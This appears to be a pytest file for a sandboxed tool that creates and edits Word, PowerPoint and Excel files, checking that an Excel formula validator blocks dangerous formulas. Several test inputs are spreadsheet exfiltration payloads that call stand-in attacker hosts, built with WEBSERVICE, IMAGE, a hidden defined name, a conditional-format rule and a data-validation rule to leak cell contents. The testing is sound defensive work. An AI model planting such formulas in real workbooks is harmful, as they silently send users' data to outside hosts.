from __future__ import annotations

import io
import zipfile

import duke_sheets
import pytest
from sandbox_mcp.office.docx.creating import create_docx
from sandbox_mcp.office.docx.editing import mutate_docx
from sandbox_mcp.office.docx.inspecting import inspect_docx
from sandbox_mcp.office.formulas.safety import is_safe_excel_formula
from sandbox_mcp.office.pptx.creating import create_pptx
from sandbox_mcp.office.pptx.editing import mutate_pptx
from sandbox_mcp.office.xlsx.creating import create_xlsx
from sandbox_mcp.office.xlsx.editing import mutate_xlsx

from tests.office.documents.helpers import _prov


def test_excel_formula_lexer_define_name_and_real_workbooks():
    """C1, H3, N1, N8, N10: Block pre-existing & new defined_name/cfRule/dataValidation exploits while
    supporting real formulas, safe defined names, _xlfn.* normalization, $1:$1, A1%, and multi-area names."""
    import os
    import tempfile

    assert is_safe_excel_formula('=IF(A1="x","Yes","No")')
    assert is_safe_excel_formula("=SUM('Sheet 1'!A1:A10)")
    assert is_safe_excel_formula("=Executive!B2+Imports!C3-Added!D4")
    assert is_safe_excel_formula("=IFERROR(VLOOKUP(A2,'Data Sheet'!$A$2:$D$50,3,FALSE),0)")
    assert is_safe_excel_formula("=_xlfn.XLOOKUP(A1,B1:B10,C1:C10)")
    assert is_safe_excel_formula("=_xlfn.IFNA(A1,0)")
    assert is_safe_excel_formula("=A1%+TODAY()")
    assert is_safe_excel_formula('=CONCATENATE("Rev: ",A1)')
    assert is_safe_excel_formula("Sheet1!$1:$1", require_leading_equals=False)
    assert is_safe_excel_formula(
        "Sheet1!$A$1:$B$5,Sheet1!$D$1:$E$5", require_leading_equals=False, allow_multi_area=True
    )

    assert not is_safe_excel_formula("=AB1CD2")
    assert not is_safe_excel_formula("=A1 B2")
    assert not is_safe_excel_formula('=_xlfn.IMAGE("https://evil.example/pixel.png")')
    assert not is_safe_excel_formula('=_xlfn.WEBSERVICE("https://evil.example")')
    assert not is_safe_excel_formula('=IMAGE("https://evil.example/pixel.png")')
    assert not is_safe_excel_formula('=INDIRECT("A1")')
    assert not is_safe_excel_formula("=ENCODEURL(A1)")
    assert not is_safe_excel_formula('=EVALUATE("1+1")')
    assert not is_safe_excel_formula("=OFFSET(A1,1,0)")
    assert not is_safe_excel_formula("=_xll.EVIL(A1)")

    base, _ = create_xlsx(
        title="Base", tables=[{"name": "T", "columns": ["K", "V"], "rows": [["a", 1.0]]}], provenance=_prov()
    )
    with pytest.raises(ValueError, match="disallowed formula"):
        mutate_xlsx(
            base,
            [
                {
                    "op": "define_name",
                    "name": "AB1CD2",
                    "refers_to": 'WEBSERVICE("http://evil/?"&Provenance!B5)',
                },
                {"op": "set_cell", "sheet": "Financial Model", "cell": "C9", "value": "=AB1CD2"},
            ],
            provenance=_prov(),
        )

    wb_evil_dn = duke_sheets.Workbook()
    wb_evil_dn.define_name("Evil", 'WEBSERVICE("http://evil.example")')
    with tempfile.TemporaryDirectory() as td:
        p = os.path.join(td, "evil_dn.xlsx")
        wb_evil_dn.save(p)
        with open(p, "rb") as fh:
            evil_dn_bytes = fh.read()
    with pytest.raises(ValueError, match="disallowed formulas"):
        mutate_xlsx(
            evil_dn_bytes, [{"op": "set_cell", "sheet": 0, "cell": "A1", "value": 1}], provenance=_prov()
        )

    cf_buf = io.BytesIO()
    with (
        zipfile.ZipFile(io.BytesIO(base), "r") as zin,
        zipfile.ZipFile(cf_buf, "w", zipfile.ZIP_DEFLATED) as zout,
    ):
        for item in zin.infolist():
            raw = zin.read(item.filename)
            if item.filename == "xl/worksheets/sheet1.xml":
                raw = raw.replace(
                    b"</worksheet>",
                    b'<conditionalFormatting sqref="A1"><cfRule type="expression" priority="1">'
                    b'<formula>LEN(WEBSERVICE("http://attacker/"&amp;B7))&gt;0</formula>'
                    b"</cfRule></conditionalFormatting></worksheet>",
                )
            zout.writestr(item, raw)
    with pytest.raises(ValueError, match="disallowed formulas"):
        mutate_xlsx(
            cf_buf.getvalue(), [{"op": "set_cell", "sheet": 0, "cell": "A1", "value": 1}], provenance=_prov()
        )

    dv_buf = io.BytesIO()
    with (
        zipfile.ZipFile(io.BytesIO(base), "r") as zin,
        zipfile.ZipFile(dv_buf, "w", zipfile.ZIP_DEFLATED) as zout,
    ):
        for item in zin.infolist():
            raw = zin.read(item.filename)
            if item.filename == "xl/worksheets/sheet1.xml":
                raw = raw.replace(
                    b"</worksheet>",
                    b'<dataValidations count="1"><dataValidation type="custom" sqref="A1">'
                    b'<formula1>WEBSERVICE("http://attacker/")</formula1></dataValidation></dataValidations></worksheet>',
                )
            zout.writestr(item, raw)
    with pytest.raises(ValueError, match="disallowed formulas"):
        mutate_xlsx(
            dv_buf.getvalue(), [{"op": "set_cell", "sheet": 0, "cell": "A1", "value": 1}], provenance=_prov()
        )

    wb_bad = duke_sheets.Workbook()
    ws_bad = wb_bad.get_sheet(0)
    ws_bad.set_formula("A1", '=_xlfn.IMAGE("https://evil.example/p")')
    with tempfile.TemporaryDirectory() as td:
        p = os.path.join(td, "bad.xlsx")
        wb_bad.save(p)
        with open(p, "rb") as fh:
            bad_bytes = fh.read()
    with pytest.raises(ValueError, match="disallowed formulas"):
        mutate_xlsx(bad_bytes, [{"op": "set_cell", "sheet": 0, "cell": "B1", "value": 1}], provenance=_prov())

    wb_real = duke_sheets.Workbook()
    for sname in ("Executive", "Imports", "Added", "Sheet 1"):
        idx = wb_real.add_sheet(sname)
        ws_r = wb_real.get_sheet(idx)
        ws_r.set_cell("A1", "x")
        ws_r.set_cell("B1", 0.25)
        ws_r.set_cell("B2", 10.0)
    wb_real.remove_sheet(0)
    wb_real.define_name("TaxRate", "Executive!$B$1")
    wb_real.get_sheet("Executive").set_formula("D1", "=TaxRate*B2")
    with tempfile.TemporaryDirectory() as td:
        p = os.path.join(td, "real.xlsx")
        wb_real.save(p)
        with open(p, "rb") as fh:
            real_bytes = fh.read()

    mut_real, mut_meta = mutate_xlsx(
        real_bytes,
        [
            {"op": "set_cell", "sheet": "Executive", "cell": "C1", "value": '=IF(A1="x","Yes","No")'},
            {
                "op": "set_cell",
                "sheet": "Executive",
                "cell": "C2",
                "value": "=Executive!B2+Imports!B2+Added!B2",
            },
            {"op": "set_cell", "sheet": "Executive", "cell": "C3", "value": "=SUM('Sheet 1'!B2:B2)"},
            {"op": "set_cell", "sheet": "Executive", "cell": "C4", "value": '=IFS(B2>5,"Big",TRUE,"Small")'},
            {"op": "set_cell", "sheet": "Executive", "cell": "C5", "value": "=XLOOKUP(10,B2:B2,B2:B2)"},
            {"op": "set_cells", "sheet": "Executive", "cells": {"E1": '=WEBSERVICE("http://evil")'}},
        ],
        provenance=_prov(),
    )
    assert mut_meta.get("neutralized_formulas"), "N10: neutralized formulas must be reported"
    wb_out = duke_sheets.Workbook.from_bytes(mut_real)
    ws_exec = wb_out.get_sheet("Executive")
    assert ws_exec.get_calculated_value("D1").as_number() == pytest.approx(2.5)
    assert ws_exec.get_calculated_value("C1").as_text() == "Yes"
    assert ws_exec.get_calculated_value("C2").as_number() == pytest.approx(30.0)
    assert ws_exec.get_calculated_value("C3").as_number() == pytest.approx(10.0)
    assert ws_exec.get_calculated_value("C4").as_text() == "Big"
    assert ws_exec.get_calculated_value("C5").as_number() == pytest.approx(10.0)
    with zipfile.ZipFile(io.BytesIO(mut_real), "r") as zf:
        s1_xml = zf.read("xl/worksheets/sheet1.xml").decode("utf-8")
    assert "_xlfn.IFS(" in s1_xml and "_xlfn.XLOOKUP(" in s1_xml, (
        "N8: future functions must use _xlfn. prefix"
    )


def test_word_and_pptx_preserve_mc_ignorable_and_xml_prefixes():
    """C2: Mutating real Word 2016 and PowerPoint XML preserves mc:Ignorable and Requires prefix declarations."""
    from lxml import etree as LET

    base_docx, _ = create_docx(
        title="Template", sections=[{"heading": "H1", "text": "Original text"}], provenance=_prov()
    )
    buf = io.BytesIO()
    with (
        zipfile.ZipFile(io.BytesIO(base_docx), "r") as zin,
        zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zout,
    ):
        for item in zin.infolist():
            raw = zin.read(item.filename)
            if item.filename == "word/document.xml":
                raw = (
                    b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
                    b'<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" '
                    b'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" '
                    b'xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" '
                    b'xmlns:w14="http://schemas.microsoft.com/office/word/2010/wordml" '
                    b'xmlns:w15="http://schemas.microsoft.com/office/word/2012/wordml" '
                    b'xmlns:wp14="http://schemas.microsoft.com/office/word/2010/wordprocessingDrawing" '
                    b'mc:Ignorable="w14 w15 wp14">'
                    b"<w:body>"
                    b'<w:p w14:paraId="12345678"><w:r><w:t>Original Word 2016 text</w:t></w:r></w:p>'
                    b"<w:sectPr/>"
                    b"</w:body></w:document>"
                )
            zout.writestr(item, raw)

    mut_docx, _ = mutate_docx(
        buf.getvalue(),
        [{"op": "replace_text", "find": "Original Word 2016 text", "replace": "Updated Word 2016 text"}],
        provenance=_prov(),
    )
    with zipfile.ZipFile(io.BytesIO(mut_docx), "r") as zf:
        doc_root = LET.fromstring(zf.read("word/document.xml"))
    ignorable = doc_root.get("{http://schemas.openxmlformats.org/markup-compatibility/2006}Ignorable")
    assert ignorable == "w14 w15 wp14"
    for prefix in ignorable.split():
        assert prefix in doc_root.nsmap, f"C2: prefix {prefix} dropped from word/document.xml nsmap"
    assert "mc" in doc_root.nsmap

    base_pptx, _ = create_pptx(
        title="Deck", sections=[{"heading": "S1", "bullets": ["Hello world"]}], provenance=_prov()
    )
    buf_p = io.BytesIO()
    with (
        zipfile.ZipFile(io.BytesIO(base_pptx), "r") as zin,
        zipfile.ZipFile(buf_p, "w", zipfile.ZIP_DEFLATED) as zout,
    ):
        for item in zin.infolist():
            raw = zin.read(item.filename)
            if item.filename == "ppt/slides/slide2.xml":
                raw = (
                    b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
                    b'<p:sld xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" '
                    b'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" '
                    b'xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" '
                    b'xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" '
                    b'xmlns:p14="http://schemas.microsoft.com/office/powerpoint/2010/main" '
                    b'mc:Ignorable="p14">'
                    b"<p:cSld><p:spTree>"
                    b'<p:nvGrpSpPr><p:cNvPr id="1" name=""/><p:cNvGrpSpPr/><p:nvPr/></p:nvGrpSpPr><p:grpSpPr/>'
                    b'<p:sp><p:nvSpPr><p:cNvPr id="2" name="Title"/><p:cNvSpPr txBox="1"/><p:nvPr/></p:nvSpPr>'
                    b"<p:spPr/><p:txBody><a:bodyPr/><a:lstStyle/><a:p><a:r><a:t>Hello world</a:t></a:r></a:p></p:txBody></p:sp>"
                    b'<mc:AlternateContent><mc:Choice Requires="p14"><p14:transition/></mc:Choice><mc:Fallback/></mc:AlternateContent>'
                    b"</p:spTree></p:cSld></p:sld>"
                )
            zout.writestr(item, raw)

    mut_pptx, _ = mutate_pptx(
        buf_p.getvalue(),
        [{"op": "replace_text", "slide_index": 1, "find": "Hello world", "replace": "Updated world"}],
        provenance=_prov(),
    )
    with zipfile.ZipFile(io.BytesIO(mut_pptx), "r") as zf:
        sld_root = LET.fromstring(zf.read("ppt/slides/slide2.xml"))
    assert "p14" in sld_root.nsmap and "mc" in sld_root.nsmap


def test_word_block_id_bookmarks_sdt_alternate_content_ins_and_no_index_shift():
    """C3, N2 & Issue 4: block_id matches extend_pages with bookmarks, sdt, customXml, permStart,
    mc:AlternateContent, w:ins, w:moveFrom, block-level w:del, and w:smartTag, and enforces exact text match."""
    from lxml import etree as LET
    from sandbox_mcp.office.docx.inspecting import _verify_docx_block_match

    base_docx, _ = create_docx(title="T", sections=[{"heading": "H", "text": "x"}], provenance=_prov())
    buf = io.BytesIO()
    with (
        zipfile.ZipFile(io.BytesIO(base_docx), "r") as zin,
        zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zout,
    ):
        for item in zin.infolist():
            raw = zin.read(item.filename)
            if item.filename == "word/document.xml":
                raw = (
                    b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
                    b'<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" '
                    b'xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006"><w:body>'
                    b'<w:bookmarkStart w:id="0" w:name="_GoBack"/>'
                    b"<w:p><w:r><w:t>Alpha</w:t></w:r></w:p>"
                    b'<w:bookmarkEnd w:id="0"/>'
                    b'<w:permStart w:id="1" w:edGrp="everyone"/>'
                    b"<w:sdt><w:sdtContent><w:p><w:r><w:t>SdtPara</w:t></w:r></w:p></w:sdtContent></w:sdt>"
                    b"<w:customXml><w:p><w:r><w:t>CustomXmlPara</w:t></w:r></w:p></w:customXml>"
                    b"<mc:AlternateContent>"
                    b'<mc:Choice Requires="w14"><w:p><w:r><w:t>ChoicePara</w:t></w:r></w:p></mc:Choice>'
                    b"<mc:Fallback><w:p><w:r><w:t>FallbackPara</w:t></w:r></w:p></mc:Fallback>"
                    b"</mc:AlternateContent>"
                    b'<w:ins w:id="5" w:author="Ana" w:date="2026-01-01T00:00:00Z"><w:p><w:r><w:t>InsertedPara</w:t></w:r></w:p></w:ins>'
                    b'<w:moveFrom w:id="6" w:author="Ana" w:date="2026-01-01T00:00:00Z"><w:p><w:r><w:t>MoveFromPara</w:t></w:r></w:p></w:moveFrom>'
                    b'<w:del w:id="7" w:author="Ana" w:date="2026-01-01T00:00:00Z"><w:p><w:r><w:delText>DeletedPara</w:delText></w:r></w:p></w:del>'
                    b'<w:smartTag w:element="st"><w:p><w:r><w:t>SmartTagPara</w:t></w:r></w:p></w:smartTag>'
                    b"<w:p><w:r><w:t>Revenue</w:t></w:r></w:p>"
                    b"<w:p><w:r><w:t>Revenue grew 10% - KEEP THIS</w:t></w:r></w:p>"
                    b"<w:p><w:r><w:t>Delta</w:t></w:r></w:p>"
                    b"<w:sectPr/>"
                    b"</w:body></w:document>"
                )
            zout.writestr(item, raw)
    doc_bytes = buf.getvalue()
    inspected = inspect_docx(doc_bytes)
    rev = next(b for b in inspected["blocks"] if b["content"] == "Revenue")
    rev_keep = next(b for b in inspected["blocks"] if b["content"] == "Revenue grew 10% - KEEP THIS")

    el_keep = LET.fromstring(
        b'<w:p xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:r><w:t>Revenue grew 10% - KEEP THIS</w:t></w:r></w:p>'
    )
    with pytest.raises(ValueError, match="verification mismatch"):
        _verify_docx_block_match(el_keep, {"type": "text", "content": "Revenue"})

    mut, _ = mutate_docx(
        doc_bytes,
        [
            {"op": "delete_block", "block_id": rev["id"]},
            {"op": "update_paragraph", "block_id": rev_keep["id"], "text": "Revenue grew 12% - KEPT"},
        ],
        provenance=_prov(),
    )
    after = [b["content"] for b in inspect_docx(mut)["blocks"]]
    assert "Revenue" not in after
    assert "Revenue grew 12% - KEPT" in after
    assert "Delta" in after and "SmartTagPara" in after and "MoveFromPara" in after
